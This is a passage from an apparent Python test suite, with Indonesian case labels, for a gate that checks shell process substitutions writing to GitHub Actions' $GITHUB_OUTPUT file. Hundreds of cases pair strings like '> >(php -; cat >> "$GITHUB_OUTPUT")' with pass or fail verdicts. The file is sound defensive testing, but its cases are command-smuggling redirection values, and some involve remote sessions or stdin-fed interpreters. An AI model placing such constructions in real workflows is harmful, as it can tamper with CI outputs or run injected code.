                        'pee -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249z',
                        '> >(bc -h; cat >> "$GITHUB_OUTPUT")',
                        'bc -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249za',
                        '> >(ed -h; cat >> "$GITHUB_OUTPUT")',
                        'ed -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zb',
                        '> >(bat -h; cat >> "$GITHUB_OUTPUT")',
                        'bat -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zc',
                        '> >(rev -h; cat >> "$GITHUB_OUTPUT")',
                        'rev -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zd',
                        '> >(dc -v; cat >> "$GITHUB_OUTPUT")',
                        'dc -v: versi dc modern keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249ze',
                        '> >(lz4 -H; cat >> "$GITHUB_OUTPUT")',
                        'lz4 -H: bantuan panjang keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zf',
                        '> >(ssh -l -V host; cat >> "$GITHUB_OUTPUT")',
                        'ssh -l -V host: -V adalah nama pengguna -l, sesi membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zg',
                        '> >(ssh -l --help host; cat >> "$GITHUB_OUTPUT")',
                        'ssh -l --help host: --help adalah nama pengguna -l, sesi membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zh',
                        '> >(ed -p -V; cat >> "$GITHUB_OUTPUT")',
                        'ed -p -V: -V adalah prompt -p, ed membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zi',
                        '> >(pg -p -V; cat >> "$GITHUB_OUTPUT")',
                        'pg -p -V: -V adalah prompt -p, pg membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zj',
                        '> >(bat --file-name -V; cat >> "$GITHUB_OUTPUT")',
                        'bat --file-name -V: -V adalah nama berkas, bat membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zk',
                        '> >(less -o -V; cat >> "$GITHUB_OUTPUT")',
                        'less -o -V: -V adalah berkas log -o, less membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zl',
                        '> >(less -t -V; cat >> "$GITHUB_OUTPUT")',
                        'less -t -V: -V adalah tag -t, less membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zm',
                        '> >(bc -e -v; cat >> "$GITHUB_OUTPUT")',
                        'bc -e -v: -v adalah ekspresi -e, bc membaca stdin sesudahnya: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zn',
                        '> >(lzip -o -h; cat >> "$GITHUB_OUTPUT")',
                        'lzip -o -h: -h adalah berkas keluaran -o, lzip membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zo',
                        '> >(vipe --suffix -h; cat >> "$GITHUB_OUTPUT")',
                        'vipe --suffix -h: -h adalah sufiks, vipe membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zp',
                        '> >(dc -e -h; cat >> "$GITHUB_OUTPUT")',
                        'dc -e -h: -h adalah ekspresi -e, dc -e menggantikan stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zq',
                        '> >(dc -f -h; cat >> "$GITHUB_OUTPUT")',
                        'dc -f -h: -h adalah berkas -f (tak ada, galat), stdin tak dibaca: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zr',
                        '> >(lzip -f -h; cat >> "$GITHUB_OUTPUT")',
                        'lzip -f -h: -f adalah bendera force, -h informasional: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zs',
                        '> >(lz4 -f -h; cat >> "$GITHUB_OUTPUT")',
                        'lz4 -f -h: -f adalah bendera force, -h informasional: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zt',
                        '> >(lz4 -t -h; cat >> "$GITHUB_OUTPUT")',
                        'lz4 -t -h: -t adalah bendera test, -h informasional: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zu',
                        '> >(ssh -t -V; cat >> "$GITHUB_OUTPUT")',
                        'ssh -t -V: -t adalah bendera tty, -V informasional: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zv',
                        '> >(bat -f -V; cat >> "$GITHUB_OUTPUT")',
                        'bat -f -V: -f adalah bendera force-colorize, -V informasional: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zw',
                        '> >(more -f -V; cat >> "$GITHUB_OUTPUT")',
                        'more -f -V: -f adalah bendera, -V informasional: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zx',
                        '> >(rev -f -V; cat >> "$GITHUB_OUTPUT")',
                        'rev -f -V: rev tak punya -f, -V informasional: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zy',
                        '> >(sponge -a -h; cat >> "$GITHUB_OUTPUT")',
                        'sponge -a -h: -a adalah bendera append, -h informasional: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zz',
                        '> >(sort -h; cat >> "$GITHUB_OUTPUT")',
                        'sort -h: -h adalah bendera human-numeric-sort, sort membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zza',
                        '> >(sort -V; cat >> "$GITHUB_OUTPUT")',
                        'sort -V: -V adalah bendera version-sort, sort membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zzb',
                        '> >(nl -h; cat >> "$GITHUB_OUTPUT")',
                        'nl -h: -h bernilai dan menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zzc',
                        '> >(less -h; cat >> "$GITHUB_OUTPUT")',
                        'less -h: -h bernilai dan menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249zzd',
                        '> >(hexdump -v; cat >> "$GITHUB_OUTPUT")',
                        'hexdump -v: -v adalah bendera no-squeezing, hexdump membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zze',
                        '> >(ed -v; cat >> "$GITHUB_OUTPUT")',
                        'ed -v: -v adalah verbose, ed membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3249zzf',
                        '> >(ssh -v host; cat >> "$GITHUB_OUTPUT")',
                        'ssh -v host: -v adalah verbose, sesi membaca stdin: gerbang gagal (Audit 3249)', False)

    skenario_substitusi(tmp, 'sub3250',
                        '> >(php -r; cat >> "$GITHUB_OUTPUT")',
                        'php -r: -r menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250b',
                        '> >(php -b; cat >> "$GITHUB_OUTPUT")',
                        'php -b: -b menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250c',
                        '> >(php -S; cat >> "$GITHUB_OUTPUT")',
                        'php -S: -S menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250d',
                        '> >(php -h; cat >> "$GITHUB_OUTPUT")',
                        'php -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250e',
                        '> >(php -v -; cat >> "$GITHUB_OUTPUT")',
                        'php -v -: -v versi keluar sebelum membaca -: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250f',
                        '> >(php -h -; cat >> "$GITHUB_OUTPUT")',
                        'php -h -: -h bantuan keluar sebelum membaca -: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250g',
                        '> >(php -r -; cat >> "$GITHUB_OUTPUT")',
                        "php -r -: -r menjalankan kode -, bukan membaca stdin: gerbang lolos (Audit 3250)", True)

    skenario_substitusi(tmp, 'sub3250h',
                        '> >(php -S -; cat >> "$GITHUB_OUTPUT")',
                        'php -S -: -S nilai - tak sah (galat), server tak jalan: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250i',
                        '> >(php -b -; cat >> "$GITHUB_OUTPUT")',
                        'php -b -: -b nilai - tak sah (galat), FastCGI tak jalan: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250j',
                        '> >(php; cat >> "$GITHUB_OUTPUT")',
                        'php telanjang: membaca skrip dari stdin: gerbang gagal (Audit 3250)', False)

    skenario_substitusi(tmp, 'sub3250k',
                        '> >(php -; cat >> "$GITHUB_OUTPUT")',
                        'php -: operand - adalah stdin: gerbang gagal (Audit 3250)', False)

    skenario_substitusi(tmp, 'sub3250l',
                        '> >(php -f -; cat >> "$GITHUB_OUTPUT")',
                        'php -f -: berkas - adalah stdin: gerbang gagal (Audit 3250)', False)

    skenario_substitusi(tmp, 'sub3250m',
                        '> >(php -b /tmp/sock; cat >> "$GITHUB_OUTPUT")',
                        'php -b /tmp/sock: mode FastCGI tak membaca stdin sebagai skrip: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250n',
                        '> >(php -v; cat >> "$GITHUB_OUTPUT")',
                        'php -v: versi keluar tanpa baca stdin: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250o',
                        "> >(php -r 'echo 1;'; cat >> \"$GITHUB_OUTPUT\")",
                        "php -r 'echo 1;': menjalankan kode lalu keluar: gerbang lolos (Audit 3250)", True)

    skenario_substitusi(tmp, 'sub3250p',
                        '> >(php --help; cat >> "$GITHUB_OUTPUT")',
                        'php --help: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250q',
                        '> >(php -S localhost:8080; cat >> "$GITHUB_OUTPUT")',
                        'php -S localhost:8080: server web bawaan, stdin tak dibaca: gerbang lolos (Audit 3250)', True)

    skenario_substitusi(tmp, 'sub3250r',
                        "> >(php -r 'echo 1;' file.php; cat >> \"$GITHUB_OUTPUT\")",
                        "php -r 'echo 1;' file.php: kode jalan, file.php adalah argv: gerbang lolos (Audit 3250)", True)

    skenario_substitusi(tmp, 'sub3251',
                        '> >(ruby -r; cat >> "$GITHUB_OUTPUT")',
                        'ruby -r: -r menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251b',
                        '> >(ruby -I; cat >> "$GITHUB_OUTPUT")',
                        'ruby -I: -I menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251c',
                        '> >(ruby -C; cat >> "$GITHUB_OUTPUT")',
                        'ruby -C: -C menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251d',
                        '> >(ruby -E; cat >> "$GITHUB_OUTPUT")',
                        'ruby -E: -E menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251e',
                        '> >(ruby -F; cat >> "$GITHUB_OUTPUT")',
                        'ruby -F: -F menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251f',
                        '> >(ruby -K; cat >> "$GITHUB_OUTPUT")',
                        'ruby -K: -K menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251g',
                        '> >(ruby --encoding; cat >> "$GITHUB_OUTPUT")',
                        'ruby --encoding: --encoding menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251h',
                        '> >(ruby -h; cat >> "$GITHUB_OUTPUT")',
                        'ruby -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251i',
                        '> >(ruby --external-encoding; cat >> "$GITHUB_OUTPUT")',
                        'ruby --external-encoding: menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251j',
                        '> >(ruby --internal-encoding; cat >> "$GITHUB_OUTPUT")',
                        'ruby --internal-encoding: menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251k',
                        '> >(ruby -h -; cat >> "$GITHUB_OUTPUT")',
                        'ruby -h -: -h bantuan keluar sebelum membaca -: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251l',
                        '> >(ruby -r json; cat >> "$GITHUB_OUTPUT")',
                        'ruby -r json: pustaka dimuat, program dibaca dari stdin: gerbang gagal (Audit 3251)', False)

    skenario_substitusi(tmp, 'sub3251m',
                        '> >(ruby -I lib; cat >> "$GITHUB_OUTPUT")',
                        'ruby -I lib: jalur pustaka ditambah, program dibaca dari stdin: gerbang gagal (Audit 3251)', False)

    skenario_substitusi(tmp, 'sub3251n',
                        '> >(ruby --encoding utf-8; cat >> "$GITHUB_OUTPUT")',
                        'ruby --encoding utf-8: encoding disetel, program dibaca dari stdin: gerbang gagal (Audit 3251)', False)

    skenario_substitusi(tmp, 'sub3251o',
                        '> >(ruby; cat >> "$GITHUB_OUTPUT")',
                        'ruby telanjang: membaca program dari stdin: gerbang gagal (Audit 3251)', False)

    skenario_substitusi(tmp, 'sub3251p',
                        '> >(ruby -; cat >> "$GITHUB_OUTPUT")',
                        'ruby -: operand - adalah stdin: gerbang gagal (Audit 3251)', False)

    skenario_substitusi(tmp, 'sub3251q',
                        '> >(ruby --version; cat >> "$GITHUB_OUTPUT")',
                        'ruby --version: versi keluar tanpa baca stdin: gerbang lolos (Audit 3251)', True)

    skenario_substitusi(tmp, 'sub3251r',
                        "> >(ruby -e 'puts 1'; cat >> \"$GITHUB_OUTPUT\")",
                        "ruby -e 'puts 1': menjalankan kode lalu keluar: gerbang lolos (Audit 3251)", True)

    skenario_substitusi(tmp, 'sub3252',
                        '> >(ruby -v; cat >> "$GITHUB_OUTPUT")',
                        'ruby -v: -v verbose, versi dicetak lalu program dibaca dari stdin: gerbang gagal (Audit 3252)', False)

    skenario_substitusi(tmp, 'sub3252b',
                        '> >(ruby -v -; cat >> "$GITHUB_OUTPUT")',
                        'ruby -v -: -v verbose, program dibaca dari stdin -: gerbang gagal (Audit 3252)', False)

    skenario_substitusi(tmp, 'sub3252c',
                        '> >(ruby -v file.rb; cat >> "$GITHUB_OUTPUT")',
                        'ruby -v file.rb: -v verbose, berkas dijalankan, stdin tak dibaca: gerbang lolos (Audit 3252)', True)

    skenario_substitusi(tmp, 'sub3252d',
                        "> >(ruby -v -e 'puts 1'; cat >> \"$GITHUB_OUTPUT\")",
                        "ruby -v -e 'puts 1': -v verbose, kode dijalankan, stdin tak dibaca: gerbang lolos (Audit 3252)", True)

    skenario_substitusi(tmp, 'sub3252e',
                        '> >(ruby -v -w; cat >> "$GITHUB_OUTPUT")',
                        'ruby -v -w: -v verbose + -w peringatan, program dibaca dari stdin: gerbang gagal (Audit 3252)', False)

    skenario_substitusi(tmp, 'sub3252f',
                        '> >(ruby --version; cat >> "$GITHUB_OUTPUT")',
                        'ruby --version: hanya --version yang keluar: gerbang lolos (Audit 3252)', True)

    skenario_substitusi(tmp, 'sub3252g',
                        '> >(ruby -h; cat >> "$GITHUB_OUTPUT")',
                        'ruby -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3252)', True)

    skenario_substitusi(tmp, 'sub3252h',
                        '> >(ruby -r; cat >> "$GITHUB_OUTPUT")',
                        'ruby -r: -r menggantung (galat), stdin tak dibaca: gerbang lolos (Audit 3252)', True)

    skenario_substitusi(tmp, 'sub3252i',
                        '> >(ruby; cat >> "$GITHUB_OUTPUT")',
                        'ruby telanjang: membaca program dari stdin: gerbang gagal (Audit 3252)', False)

    skenario_substitusi(tmp, 'sub3252j',
                        '> >(php -v; cat >> "$GITHUB_OUTPUT")',
                        'php -v: -v php memang versi lalu keluar: gerbang lolos (Audit 3252)', True)

    skenario_substitusi(tmp, 'sub3252k',
                        '> >(php -v -; cat >> "$GITHUB_OUTPUT")',
                        'php -v -: -v php versi keluar sebelum membaca -: gerbang lolos (Audit 3252)', True)

    skenario_substitusi(tmp, 'sub3253',
                        '> >(in2csv --datetime-format "%Y" -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format "%Y" -f csv: nilai ditelan, tanpa berkas baca stdin: gerbang gagal (Audit 3253)', False)

    skenario_substitusi(tmp, 'sub3253b',
                        '> >(in2csv --datetime-format "%Y"; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format "%Y" tanpa -f: csvkit menolak (format wajib untuk stdin, in2csv.py:184): gerbang lolos (Audit 3253)', True)

    skenario_substitusi(tmp, 'sub3253c',
                        '> >(in2csv --datetime-format="%Y" -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format="%Y" -f csv: bentuk = ditelan, baca stdin: gerbang gagal (Audit 3253)', False)

    skenario_substitusi(tmp, 'sub3253d',
                        '> >(in2csv --datetime-format; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format menggantung: galat, stdin tak dibaca: gerbang lolos (Audit 3253)', True)

    skenario_substitusi(tmp, 'sub3253e',
                        '> >(in2csv --dat "%Y" -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --dat "%Y" -f csv: --dat ambigu (--date-format/--datetime-format) galat argparse: gerbang lolos (Audit 3253)', True)

    skenario_substitusi(tmp, 'sub3253f',
                        '> >(in2csv --datetime-format "%Y" file.csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format "%Y" file.csv: berkas dibaca, stdin tak dibaca: gerbang lolos (Audit 3253)', True)

    skenario_substitusi(tmp, 'sub3253g',
                        '> >(in2csv --datetime-format "%Y" -s schema.csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format "%Y" -s schema.csv: -s menetapkan format fixed, baca stdin: gerbang gagal (Audit 3253)', False)

    skenario_substitusi(tmp, 'sub3253h',
                        '> >(in2csv --datetime-format "%Y" -k key; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format "%Y" -k key: -k menetapkan format json, baca stdin: gerbang gagal (Audit 3253)', False)

    skenario_substitusi(tmp, 'sub3253i',
                        '> >(in2csv --datetime-format -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format -f csv: nilai mirip-opsi jebakan argparse: gerbang lolos (Audit 3253)', True)

    skenario_substitusi(tmp, 'sub3253j',
                        '> >(in2csv -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv -f csv: tanpa berkas baca stdin: gerbang gagal (Audit 3253)', False)

    skenario_substitusi(tmp, 'sub3253k',
                        '> >(in2csv --skip-lines 3 -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --skip-lines 3 -f csv: ulangan #24, tanpa berkas baca stdin: gerbang gagal (Audit 3253)', False)

    skenario_substitusi(tmp, 'sub3253l',
                        '> >(in2csv --datetime-format "%Y" -f bogus; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --datetime-format "%Y" -f bogus: format tak dikenal ditolak argparse: gerbang lolos (Audit 3253)', True)

    skenario_substitusi(tmp, 'sub3254',
                        '> >(nix repl -f-; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f-: -f merekat nilai - = ekspresi dari stdin: gerbang gagal (Audit 3254)', False)

    skenario_substitusi(tmp, 'sub3254b',
                        '> >(nix repl -f=-; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f=-: parser Nix memecah jadi -f + =- (args.cc:615-643), berkas =- bukan stdin: gerbang lolos (Audit 3254)', True)

    skenario_substitusi(tmp, 'sub3254c',
                        '> >(nix repl --file=-; cat >> "$GITHUB_OUTPUT")',
                        'nix repl --file=-: nilai - = ekspresi dari stdin: gerbang gagal (Audit 3254)', False)

    skenario_substitusi(tmp, 'sub3254d',
                        '> >(nix repl -f -; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f -: nilai - = ekspresi dari stdin: gerbang gagal (Audit 3254)', False)

    skenario_substitusi(tmp, 'sub3254e',
                        '> >(nix repl; cat >> "$GITHUB_OUTPUT")',
                        'nix repl polos: tertahan (tanpa -f tak ada ekspresi stdin): gerbang lolos (Audit 3254)', True)

    skenario_substitusi(tmp, 'sub3254f',
                        '> >(nix repl -f file.nix; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f file.nix: berkas dibaca, stdin tak dibaca: gerbang lolos (Audit 3254)', True)

    skenario_substitusi(tmp, 'sub3254g',
                        '> >(nix repl -f=- -; cat >> "$GITHUB_OUTPUT")',
                        'nix repl -f=- -: berkas =- (galat, tak ada) sebelum membaca -: gerbang lolos (Audit 3254)', True)

    skenario_substitusi(tmp, 'sub3255',
                        '> >(openssl enc -aes-256-cbc -k -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -aes-256-cbc -k -in: -in adalah sandi -k, stdin dibaca + dienkripsi: gerbang gagal (Audit 3255)', False)

    skenario_substitusi(tmp, 'sub3255b',
                        '> >(openssl base64 -k -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl base64 -k -in: base64 juga terima -k, -in adalah sandi, stdin dibaca: gerbang gagal (Audit 3255)', False)

    skenario_substitusi(tmp, 'sub3255c',
                        '> >(openssl aes-256-cbc -k -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl aes-256-cbc -k -in: alias cipher enc, -in adalah sandi, stdin dibaca: gerbang gagal (Audit 3255)', False)

    skenario_substitusi(tmp, 'sub3255d',
                        '> >(openssl enc -aes-256-cbc -k -in -in /tmp/in3255.txt; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -k -in -in /tmp/in3255.txt: -in kedua nyata (berkas dibaca), sandi tetap -in: gerbang lolos (Audit 3255)', True)

    skenario_substitusi(tmp, 'sub3255e',
                        '> >(openssl enc -aes-256-cbc -in /tmp/in3255.txt -k -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -in /tmp/in3255.txt -k -in: -in pertama nyata (berkas dibaca): gerbang lolos (Audit 3255)', True)

    skenario_substitusi(tmp, 'sub3255f',
                        '> >(openssl enc -aes-256-cbc -pass -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -pass -in: -in bukan sumber sandi sah, biner galat sendiri: gerbang lolos (Audit 3255)', True)

    skenario_substitusi(tmp, 'sub3255g',
                        '> >(openssl enc -aes-256-cbc -md -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -md -in: -in bukan digest sah, biner galat sendiri: gerbang lolos (Audit 3255)', True)

    skenario_substitusi(tmp, 'sub3255h',
                        '> >(openssl smime -k -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl smime -k -in: smime tak mengenal -k, skip -k tak bocor ke sini: gerbang lolos (Audit 3255)', True)

    skenario_substitusi(tmp, 'sub3255i',
                        '> >(openssl enc -aes-256-cbc -k secret; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -aes-256-cbc -k secret: tanpa -in baca stdin: gerbang gagal (Audit 3255)', False)

    skenario_substitusi(tmp, 'sub3255j',
                        '> >(openssl enc -aes-256-cbc -in file; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -aes-256-cbc -in file: berkas dibaca, stdin tak dibaca: gerbang lolos (Audit 3255)', True)

    skenario_substitusi(tmp, 'sub3255k',
                        '> >(openssl enc -aes-256-cbc -out -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -aes-256-cbc -out -in: -in adalah nilai -out (Audit 1582), stdin dibaca: gerbang gagal (Audit 3255)', False)

    skenario_substitusi(tmp, 'sub1152',
                        '> >(rlogin host; cat >> "$GITHUB_OUTPUT")',
                        'rlogin sesi interaktif: gerbang gagal (Audit 2039)', False)

    skenario_substitusi(tmp, 'sub1153',
                        '> >(rsh host; cat >> "$GITHUB_OUTPUT")',
                        'rsh tanpa perintah mode rlogin: gerbang gagal (Audit 2039)', False)

    skenario_substitusi(tmp, 'sub1154',
                        '> >(gst-launch-1.0 fdsrc fd=0 ! fakesink; cat >> "$GITHUB_OUTPUT")',
                        'fdsrc fd=0 membaca stdin: gerbang gagal (Audit 2040)', False)

    skenario_substitusi(tmp, 'sub1155',
                        '> >(R CMD BATCH --vanilla -- -; cat >> "$GITHUB_OUTPUT")',
                        "opsi BATCH sebelum '-- -': gerbang gagal (Audit 2041)", False)

    skenario_substitusi(tmp, 'sub1156',
                        '> >(docker --tlscert cert.pem load; cat >> "$GITHUB_OUTPUT")',
                        'opsi TLS global docker bernilai: gerbang gagal (Audit 2042)', False)

    skenario_substitusi(tmp, 'sub1157',
                        '> >(podman --storage-driver build load; cat >> "$GITHUB_OUTPUT")',
                        'opsi global podman tambahan bernilai: gerbang gagal (Audit 2043)', False)

    skenario_substitusi(tmp, 'sub1158',
                        '> >(buildah bud -v --stdin .; cat >> "$GITHUB_OUTPUT")',
                        '-v buildah menelan --stdin: gerbang lolos (Audit 2044)', True)

    skenario_substitusi(tmp, 'sub1159',
                        '> >(minikube --user bob ssh; cat >> "$GITHUB_OUTPUT")',
                        'opsi warisan minikube --user bernilai: gerbang gagal (Audit 2045)', False)

    skenario_substitusi(tmp, 'sub1160',
                        '> >(vagrant ssh --command -h; cat >> "$GITHUB_OUTPUT")',
                        '-h nilai --command vagrant bukan bantuan: gerbang gagal (Audit 2046)', False)

    skenario_substitusi(tmp, 'sub1161',
                        '> >(guix repl -t machine; cat >> "$GITHUB_OUTPUT")',
                        '-t guix repl bernilai: gerbang gagal (Audit 2047)', False)

    skenario_substitusi(tmp, 'sub3212',
                        '> >(guix repl -l /tmp/f.scm; cat >> "$GITHUB_OUTPUT")',
                        'guix repl -l bukan opsi (galat, tak baca stdin): gerbang lolos (Audit 3212)', True)

    skenario_substitusi(tmp, 'sub3212b',
                        '> >(guix repl --load /tmp/f.scm; cat >> "$GITHUB_OUTPUT")',
                        'guix repl --load bukan opsi (galat, tak baca stdin): gerbang lolos (Audit 3212)', True)

    skenario_substitusi(tmp, 'sub3212c',
                        '> >(guix repl -L /tmp; cat >> "$GITHUB_OUTPUT")',
                        'guix repl -L bernilai: REPL baca stdin: gerbang gagal (Audit 3212)', False)

    skenario_substitusi(tmp, 'sub3212d',
                        '> >(guix repl -L /tmp -l /tmp/f.scm; cat >> "$GITHUB_OUTPUT")',
                        'guix repl -l tetap bukan opsi walau sesudah -L: gerbang lolos (Audit 3212)', True)

    skenario_substitusi(tmp, 'sub3212e',
                        '> >(guix repl f.scm; cat >> "$GITHUB_OUTPUT")',
                        'guix repl berkas skrip tanpa -i: tak baca stdin: gerbang lolos (Audit 3212)', True)

    skenario_substitusi(tmp, 'sub1162',
                        '> >(irb; cat >> "$GITHUB_OUTPUT")',
                        'irb membaca ekspresi dari stdin: gerbang gagal (Audit 2052)', False)

    skenario_substitusi(tmp, 'sub3213',
                        '> >(irb --prompt-mode simple; cat >> "$GITHUB_OUTPUT")',
                        'irb --prompt-mode bernilai: baca stdin: gerbang gagal (Audit 3213)', False)

    skenario_substitusi(tmp, 'sub3213b',
                        '> >(irb --context-mode 0; cat >> "$GITHUB_OUTPUT")',
                        'irb --context-mode bernilai: baca stdin: gerbang gagal (Audit 3213)', False)

    skenario_substitusi(tmp, 'sub3213c',
                        '> >(irb --back-trace-limit 5; cat >> "$GITHUB_OUTPUT")',
                        'irb --back-trace-limit bernilai: baca stdin: gerbang gagal (Audit 3213)', False)

    skenario_substitusi(tmp, 'sub3213d',
                        '> >(irb --prompt-mode simple script.rb; cat >> "$GITHUB_OUTPUT")',
                        'irb --prompt-mode bernilai tapi ada skrip: gerbang lolos (Audit 3213)', True)

    skenario_substitusi(tmp, 'sub3213e',
                        '> >(irb --encoding utf-8 --extra-doc-dir /tmp/docs -W 2; cat >> "$GITHUB_OUTPUT")',
                        'irb --encoding/--extra-doc-dir/-W bernilai: baca stdin: gerbang gagal (Audit 3213)', False)

    skenario_substitusi(tmp, 'sub3213f',
                        '> >(irb --echo-limit 5; cat >> "$GITHUB_OUTPUT")',
                        'irb --echo-limit bukan opsi (UnrecognizedSwitch): gerbang lolos (Audit 3213)', True)

    skenario_substitusi(tmp, 'sub3213g',
                        '> >(irb --prompt-mode=simple; cat >> "$GITHUB_OUTPUT")',
                        'irb --prompt-mode bentuk =: baca stdin: gerbang gagal (Audit 3213)', False)

    skenario_substitusi(tmp, 'sub3213h',
                        '> >(irb --inspect --prompt simple; cat >> "$GITHUB_OUTPUT")',
                        'irb --inspect tak menelan opsi berikut: baca stdin: gerbang gagal (Audit 3213)', False)

    skenario_substitusi(tmp, 'sub1163',
                        '> >(litecli; cat >> "$GITHUB_OUTPUT")',
                        'litecli membaca stdin saat terpipa: gerbang gagal (Audit 2053)', False)

    skenario_substitusi(tmp, 'sub1164',
                        '> >(mycli; cat >> "$GITHUB_OUTPUT")',
                        'mycli modus batch dari stdin: gerbang gagal (Audit 2054)', False)

    skenario_substitusi(tmp, 'sub1165',
                        '> >(usql; cat >> "$GITHUB_OUTPUT")',
                        'usql membaca masukan dari pipa: gerbang gagal (Audit 2055)', False)

    skenario_substitusi(tmp, 'sub3224p',
